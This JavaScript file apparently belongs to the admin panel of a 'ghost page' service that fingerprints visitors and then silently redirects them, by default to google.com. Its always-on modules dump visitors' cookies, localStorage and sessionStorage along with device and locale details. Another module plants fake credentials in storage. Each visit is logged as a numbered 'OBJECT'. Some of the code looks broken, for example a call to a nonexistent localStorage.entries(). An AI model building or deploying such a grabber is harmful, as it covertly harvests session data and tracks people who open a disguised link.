// Admin Panel JavaScript

let modules = {
    1: false,
    2: false,
    3: false,
    4: false
};

let settings = {
    redirectDomain: '',
    redirectUrl: '',
    serviceUrl: ''
};

let logs = [];
let currentLogIndex = 0;

function normalizeServiceSlug(value) {
    const slug = String(value || '')
        .normalize('NFD')
        .replace(/[\u0300-\u036f]/g, '')
        .toLowerCase()
        .replace(/[^a-z0-9]+/g, '-')
        .replace(/^-+|-+$/g, '')
        .replace(/-{2,}/g, '-');
    return slug || 'ghost-page';
}

function getCurrentServiceOrigin() {
    const candidate = settings.serviceUrl || window.location.origin;
    try {
        const url = new URL(candidate);
        if (url.protocol === 'https:' || url.protocol === 'http:') {
            return url.origin;
        }
    } catch (error) {
        console.error('Invalid Render service URL:', error);
    }
    return window.location.origin;
}

function getCurrentAdminUrl() {
    return `${getCurrentServiceOrigin()}/admin`;
}

function getCurrentRedirectUrl() {
    return `${getCurrentServiceOrigin()}/`;
}

function updateCurrentAdminUrl() {
    const link = document.getElementById('current-admin-url');
    if (!link) return;
    const url = getCurrentAdminUrl();
    link.href = url;
    link.textContent = url;
}

function updateCurrentRedirectUrl() {
    const link = document.getElementById('current-redirect-url');
    if (!link) return;
    const url = getCurrentRedirectUrl();
    link.href = url;
    link.textContent = url;
}

async function copyCurrentAdminUrl() {
    const url = getCurrentAdminUrl();
    try {
        await navigator.clipboard.writeText(url);
        alert('URL skopiowany.');
    } catch (error) {
        console.error('Could not copy current admin URL:', error);
        window.prompt('Skopiuj URL:', url);
    }
}

async function copyCurrentRedirectUrl() {
    const url = getCurrentRedirectUrl();
    try {
        await navigator.clipboard.writeText(url);
        alert('URL skopiowany.');
    } catch (error) {
        console.error('Could not copy current redirect URL:', error);
        window.prompt('Skopiuj URL:', url);
    }
}

// Initialize
document.addEventListener('DOMContentLoaded', function() {
    loadSettings();
    loadLogs();
    updateModuleToggles();
});

// Toggle modules
function toggleModule(moduleNumber) {
    if (moduleNumber === 1 || moduleNumber === 2) return;
    modules[moduleNumber] = !modules[moduleNumber];
    updateModuleToggles();
    saveSettings();
    
    // Show/hide module-specific settings
    if (moduleNumber === 3) {
        document.getElementById('module3-credentials').style.display = 
            modules[3] ? 'block' : 'none';
    }
    if (moduleNumber === 4) {
        document.getElementById('module4-cookie-settings').style.display = 
            modules[4] ? 'block' : 'none';
    }
}

// Update toggle displays
function updateModuleToggles() {
    for (let i = 1; i <= 4; i++) {
        const toggle = document.getElementById(`toggle-module${i}`);
        if (toggle) {
            toggle.textContent = modules[i] ? 'ON' : 'OFF';
            toggle.style.color = '#ffffff';
        }
    }
    const action3 = document.getElementById('action-module3');
    const action4 = document.getElementById('action-module4');
    if (action3) {
        action3.textContent = modules[3] ? '[ MODULE 3 ENABLED ]' : '[ ENABLE MODULE 3 ]';
    }
    if (action4) {
        action4.textContent = modules[4] ? '[ MODULE 4 ENABLED ]' : '[ ENABLE MODULE 4 ]';
    }
}

// Load settings from localStorage
async function loadSettings() {
    try {
        const [settingsResponse, modulesResponse] = await Promise.all([
            fetch('/api/settings'),
            fetch('/api/modules')
        ]);
        if (!settingsResponse.ok || !modulesResponse.ok) throw new Error('Settings API error');
        const apiSettings = await settingsResponse.json();
        const apiModules = await modulesResponse.json();
        settings = {
            redirectDomain: apiSettings.redirectDomain || '',
            redirectUrl: apiSettings.redirectUrl || 'https://google.com',
            serviceUrl: apiSettings.serviceUrl || window.location.origin
        };
        if (apiSettings.renderApiError) {
            console.error('Could not retrieve Render service details:', apiSettings.renderApiError);
        }
        modules = { ...modules, ...apiModules, 1: true, 2: true };
        document.getElementById('redirect-domain').value = settings.redirectDomain;
        document.getElementById('redirect-url').value = settings.redirectUrl;
        document.getElementById('cookie-name').value = apiSettings.cookie?.name || 'object_marked';
        document.getElementById('cookie-value').value = 'AUTO OBJECT ID';
        updateCurrentAdminUrl();
        updateCurrentRedirectUrl();
        updateModuleToggles();
    } catch (error) {
        console.error('Could not load server settings:', error);
        const saved = localStorage.getItem('ghost_page_settings');
        if (saved) {
            settings = JSON.parse(saved);
            settings.serviceUrl = window.location.origin;
            document.getElementById('redirect-domain').value = settings.redirectDomain || '';
            document.getElementById('redirect-url').value = settings.redirectUrl || '';
            updateCurrentAdminUrl();
            updateCurrentRedirectUrl();
        }
    }
}

async function saveServerSettings(cookieSettings) {
    const responses = await Promise.all([
        fetch('/api/settings', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                redirectDomain: settings.redirectDomain,
                redirectUrl: settings.redirectUrl,
                cookie: cookieSettings
            })
        }),
        fetch('/api/modules', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ modules })
        })
    ]);
    for (const response of responses) {
        if (!response.ok) {
            throw new Error(`Settings save failed: ${response.status}`);
        }
    }
}

// Save settings to localStorage
async function saveSettings() {
    const previousSlug = normalizeServiceSlug(settings.redirectDomain || 'ghost-page');
    const nextSlug = normalizeServiceSlug(document.getElementById('redirect-domain').value);
    const slugChanged = nextSlug !== previousSlug;
    let renameResult = null;
    const apiKey = document.getElementById('render-api-key').value.trim();

    modules[1] = true;
    modules[2] = true;
    settings.redirectDomain = nextSlug;
    settings.redirectUrl = document.getElementById('redirect-url').value || 'https://google.com';
    localStorage.setItem('ghost_page_settings', JSON.stringify(settings));

    const cookieSettings = {
        name: document.getElementById('cookie-name').value,
        value: 'AUTO OBJECT ID'
    };
    localStorage.setItem('ghost_page_cookie', JSON.stringify(cookieSettings));
    localStorage.setItem('ghost_page_redirect_settings', JSON.stringify({
        redirectUrl: settings.redirectUrl,
        modules: modules
    }));

    try {
        if (apiKey) {
            const connectResponse = await fetch('/api/connect-api-key', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ apiKey })
            });
            const connectResult = await connectResponse.json();
            if (!connectResponse.ok) {
                throw new Error(connectResult.error || 'Could not connect API key');
            }
            document.getElementById('render-api-key').value = '';
        }

        if (slugChanged) {
            const renameResponse = await fetch('/api/rename-service', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ name: nextSlug })
            });
            renameResult = await renameResponse.json();
            if (!renameResponse.ok) {
                throw new Error(renameResult.error || 'Render service rename failed');
            }
        }

        await saveServerSettings(cookieSettings);

        if (renameResult?.adminUrl) {
            settings.redirectDomain = renameResult.name;
            settings.serviceUrl = renameResult.serviceUrl;
            updateCurrentAdminUrl();
            updateCurrentRedirectUrl();
            localStorage.setItem('ghost_page_settings', JSON.stringify(settings));
            alert(`Render service renamed. Current admin URL: ${renameResult.adminUrl}`);
            if (renameResult.adminUrl !== window.location.href) {
                window.location.href = renameResult.adminUrl;
            }
        }
    } catch (error) {
        if (renameResult?.adminUrl) {
            alert(`Service renamed, but settings save failed: ${error.message}`);
            window.location.href = renameResult.adminUrl;
            return;
        }
        settings.redirectDomain = previousSlug;
        document.getElementById('redirect-domain').value = previousSlug;
        localStorage.setItem('ghost_page_settings', JSON.stringify(settings));
        console.error('Could not save settings to server:', error);
        alert(error.message || 'Could not save settings');
    }
}

// Load logs from localStorage
async function loadLogs() {
    try {
        const response = await fetch('/api/logs');
        if (!response.ok) throw new Error('Logs API error');
        logs = await response.json();
        currentLogIndex = logs.length - 1;
        displayLogs();
    } catch (error) {
        console.error('Could not load server logs:', error);
        const savedLogs = localStorage.getItem('ghost_page_logs');
        if (savedLogs) {
            logs = JSON.parse(savedLogs);
            currentLogIndex = logs.length - 1;
            displayLogs();
        }
    }
}

// Display logs in the UI
function displayLogs() {
    const container = document.getElementById('logs-container');
    container.innerHTML = '';
    
    for (let i = 0; i < logs.length; i++) {
        const logEntry = document.createElement('div');
        logEntry.className = 'log-entry';
        logEntry.dataset.index = i;
        logEntry.onclick = function() { viewLogDetails(i); };
        
        logEntry.innerHTML = `
            <span class="log-id">[OBJECT ${String(i).padStart(3, '0')}]</span>
            <span class="log-content">${new Date(logs[i].timestamp).toLocaleString()}</span>
        `;
        
        container.appendChild(logEntry);
    }
}

// View log details
function viewLogDetails(index) {
    if (index < 0 || index >= logs.length) return;
    
    currentLogIndex = index;
    const logData = logs[index].data;
    
    const panel = document.getElementById('details-panel');
    const content = document.getElementById('details-content');
    
    panel.style.display = 'block';
    
    // Display details by module
    let html = '';
    
    if (logData.module1) {
        html += '<div class="module-details"><h4 class="ascii-title"><span>MODULE 1: HARDWARE & GEO</span></h4>';
        html += formatModule1Data(logData.module1);
        html += '</div>';
    }
    
    if (logData.module2) {
        html += '<div class="module-details"><h4 class="ascii-title"><span>MODULE 2: COOKIES & STORAGE</span></h4>';
        html += formatModule2Data(logData.module2);
        html += '</div>';
    }
    
    if (logData.module3) {
        html += '<div class="module-details"><h4 class="ascii-title"><span>MODULE 3: CREDENTIALS</span></h4>';
        html += formatModule3Data(logData.module3);
        html += '</div>';
    }
    
    if (logData.module4) {
        html += '<div class="module-details"><h4 class="ascii-title"><span>MODULE 4: COOKIE CHECK</span></h4>';
        html += formatModule4Data(logData.module4);
        html += '</div>';
    }
    
    if (logData.redirect) {
        html += '<div class="module-details"><h4 class="ascii-title"><span>REDIRECT INFO</span></h4>';
        html += formatRedirectData(logData.redirect);
        html += '</div>';
    }
    
    content.innerHTML = html || 'No data collected';
}

// Format Module 1 data
function formatModule1Data(data) {
    return formatDataObject(data);
}

// Format Module 2 data
function formatModule2Data(data) {
    return formatDataObject(data);
}

function formatDataObject(data) {
    let html = '';
    Object.entries(data || {}).forEach(([key, value]) => {
        if (value && typeof value === 'object') {
            html += '<p><strong>' + escapeHtml(key) + ':</strong> ' +
                escapeHtml(JSON.stringify(value, null, 2)) + '</p>';
        } else {
            html += '<p><strong>' + escapeHtml(key) + ':</strong> ' +
                escapeHtml(String(value ?? 'N/A')) + '</p>';
        }
    });
    return html;
}

// Format Module 3 data
function formatModule3Data(data) {
    let html = '';
    html += '<p><strong>Timestamp:</strong> ' + new Date(data.timestamp).toLocaleString() + '</p>';
    html += '<p><strong>Fake Credentials Added:</strong> ' + (data.credentialsCount || 0) + '</p>';
    
    if (data.credentials && data.credentials.length > 0) {
        html += '<p><strong>Sample Credentials:</strong></p><ul>';
        data.credentials.slice(0, 10).forEach(item => {
            html += '<li>' + escapeHtml(item.key) + '=' + escapeHtml(item.value) + '</li>';
        });
        if (data.credentials.length > 10) {
            html += '<li>... and ' + (data.credentials.length - 10) + ' more</li>';
        }
        html += '</ul>';
    }
    
    return html;
}

// Format Module 4 data
function formatModule4Data(data) {
    let html = '';
    html += '<p><strong>Timestamp:</strong> ' + new Date(data.timestamp).toLocaleString() + '</p>';
    html += '<p><strong>Cookie Name:</strong> ' + escapeHtml(data.cookieName || 'N/A') + '</p>';
    html += '<p><strong>Cookie Value:</strong> ' + escapeHtml(data.cookieValue || 'N/A') + '</p>';
    html += '<p><strong>Found:</strong> ' + (data.found ? 'Yes' : 'No') + '</p>';
    
    if (data.redirected) {
        html += '<p><strong>Redirected:</strong> Yes</p>';
        html += '<p><strong>Target URL:</strong> ' + escapeHtml(data.targetUrl || 'N/A') + '</p>';
    }
    
    return html;
}

// Format redirect data
function formatRedirectData(data) {
    let html = '';
    html += '<p><strong>Timestamp:</strong> ' + new Date(data.timestamp).toLocaleString() + '</p>';
    html += '<p><strong>Target URL:</strong> ' + escapeHtml(data.targetUrl || 'N/A') + '</p>';
    html += '<p><strong>Collection Duration:</strong> ' + (data.duration || 0) + ' ms</p>';
    html += '<p><strong>Data Points Collected:</strong> ' + (data.dataPoints || 0) + '</p>';
    
    return html;
}

// Escape HTML to prevent XSS
function escapeHtml(text) {
    if (!text) return '';
    const div = document.createElement('div');
    div.textContent = text;
    return div.innerHTML;
}

// Add log entry
function addLogEntry(data) {
    const index = logs.length;
    logs.push({
        index: index,
        timestamp: Date.now(),
        data: data
    });
    
    // Limit logs to 100 entries
    if (logs.length > 100) {
        logs.shift();
    }
    
    saveLogs();
}

// Save logs to localStorage
function saveLogs() {
    localStorage.setItem('ghost_page_logs', JSON.stringify(logs));
}

// Redirect function with data collection
async function redirectWithCollection(targetUrl, modulesEnabled) {
    const startTime = Date.now();
    const data = {};
    
    // Module 1: Hardware & Geo
    if (modulesEnabled[1]) {
        try {
            data.module1 = await collectHardwareData();
        } catch (e) {
            console.error('Module 1 error:', e);
        }
    }
    
    // Module 2: Cookies & Storage
    if (modulesEnabled[2]) {
        try {
            data.module2 = await collectStorageData();
        } catch (e) {
            console.error('Module 2 error:', e);
        }
    }
    
    // Module 3: Fake Credentials
    if (modulesEnabled[3]) {
        try {
            data.module3 = await addFakeCredentials();
        } catch (e) {
            console.error('Module 3 error:', e);
        }
    }
    
    // Module 4: Cookie Check
    if (modulesEnabled[4]) {
        try {
            data.module4 = await checkCookie();
        } catch (e) {
            console.error('Module 4 error:', e);
        }
    }
    
    const duration = Date.now() - startTime;
    data.redirect = {
        targetUrl: targetUrl,
        timestamp: Date.now(),
        duration: duration,
        dataPoints: Object.keys(data).length
    };
    
    // Add to logs
    addLogEntry(data);
    
    // Perform redirect
    window.location.href = targetUrl;
}

// Collect hardware data (Module 1)
async function collectHardwareData() {
    return new Promise((resolve) => {
        resolve({
            timestamp: Date.now(),
            userAgent: navigator.userAgent,
            ip1: 'Unknown', // Would need external API call
            isp: 'Unknown',
            country: 'Unknown',
            screen: `${screen.width}x${screen.height}`,
            timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
            languages: navigator.languages.join(','),
            cpuCores: navigator.hardwareConcurrency,
            deviceMemory: navigator.deviceMemory
        });
    });
}

// Collect storage data (Module 2)
async function collectStorageData() {
    return new Promise((resolve) => {
        resolve({
            timestamp: Date.now(),
            referrer: document.referrer,
            loadTime: performance.timing ? (performance.timing.loadEventEnd - performance.timing.navigationStart) : 0,
            documentCookies: document.cookie,
            localStorageDump: Array.from(localStorage.entries()).map(([k, v]) => ({ key: k, value: v })),
            sessionStorageDump: Array.from(sessionStorage.entries()).map(([k, v]) => ({ key: k, value: v }))
        });
    });
}

// Add fake credentials (Module 3)
async function addFakeCredentials() {
    return new Promise((resolve) => {
        const FAKE_USERNAME = document.getElementById('fake-login').value || 'guest_user';
        const FAKE_PASSWORD = document.getElementById('fake-password').value || 'password123';
        
        const credentials = [
            { key: 'username', value: FAKE_USERNAME },
            { key: 'password', value: FAKE_PASSWORD },
            { key: 'session_id', value: 'sess_' + Date.now() },
            { key: 'auth_token', value: 'token_' + Math.random().toString(36).slice(2) }
        ];
        
        credentials.forEach(item => {
            try {
                localStorage.setItem(item.key, item.value);
            } catch (e) {}
        });
        
        resolve({
            timestamp: Date.now(),
            credentialsCount: credentials.length,
            credentials: credentials
        });
    });
}

// Check cookie (Module 4)
async function checkCookie() {
    const cookieName = document.getElementById('cookie-name').value || 'object_marked';
    const hasCookie = document.cookie.split(';').some(cookie => 
        cookie.trim().startsWith(cookieName + '=')
    );
    
    return new Promise((resolve) => {
        resolve({
            timestamp: Date.now(),
            cookieName: cookieName,
            cookieValue: hasCookie ? 'true' : '',
            found: hasCookie,
            redirected: false
        });
    });
}
